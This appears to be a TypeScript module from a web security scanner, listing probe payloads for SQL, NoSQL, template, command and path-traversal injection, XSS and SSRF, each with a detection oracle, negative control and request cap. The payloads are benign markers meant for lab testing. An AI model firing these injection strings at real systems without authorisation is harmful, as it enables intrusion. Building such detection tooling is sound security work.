import type { PayloadFamily } from "../family";

export const INJECTION_FAMILIES: PayloadFamily[] = [
  { id: "sqli-error", baseValues: ["'", "\"", "1 OR 1=1", "1 OR 1=2"], risk: "medium", oracle: "Differential SQL error or stable boolean result", negativeControl: "Original value and false condition", maxRequests: 24 },
  { id: "sqli-time", baseValues: ["' OR SLEEP(5)--", "' OR SLEEP(0)--", "'; SELECT pg_sleep(5)--", "'; WAITFOR DELAY '0:0:5'--"], risk: "medium", oracle: "Dose-response delay in repeated requests", negativeControl: "Zero-delay and original baseline", maxRequests: 12 },
  { id: "ssti", baseValues: ["{{1337*1331}}", "${1337*1331}", "<%= 1337*1331 %>", "#{1337*1331}"], risk: "medium", oracle: "Calculated 1779547 without raw template", negativeControl: "Escaped literal expression", maxRequests: 16 },
  { id: "command", baseValues: [";echo MARK", "|echo MARK", "$(echo MARK)", "`echo MARK`"], risk: "high", oracle: "Unique command marker or OOB interaction", negativeControl: "Separator removed and nonexistent command", maxRequests: 16 },
  { id: "xss", baseValues: ["<b>MARK</b>", "\"onfocus=alert(1) x=\"", "<img src=x onerror=alert(1)>", "<svg/onload=alert(1)>"], risk: "medium", oracle: "Inert execution in isolated browser", negativeControl: "Escaped output without execution", maxRequests: 16 },
  { id: "ssrf", baseValues: ["http://OOB/", "http://127.0.0.1/", "http://[::1]/", "http://2130706433/"], risk: "high", oracle: "Unique OOB DNS or HTTP interaction", negativeControl: "Invalid URL and allowlisted public endpoint", maxRequests: 16 },
  { id: "nosql", baseValues: ["{\"$ne\":null}", "user[$ne]=", "{\"$gt\":\"\"}", "user[$regex]=^adm"], risk: "medium", oracle: "Stable logical differential", negativeControl: "Unknown operator and false condition", maxRequests: 16 },
  { id: "traversal", baseValues: ["../../../CANARY", "..%2f..%2fCANARY", "....//....//CANARY", "..%c0%afCANARY"], risk: "high", oracle: "Synthetic canary outside the permitted directory in lab", negativeControl: "Public file inside the permitted directory", maxRequests: 12 },
];

export const FAMILY_IDS = INJECTION_FAMILIES.map((family) => family.id);
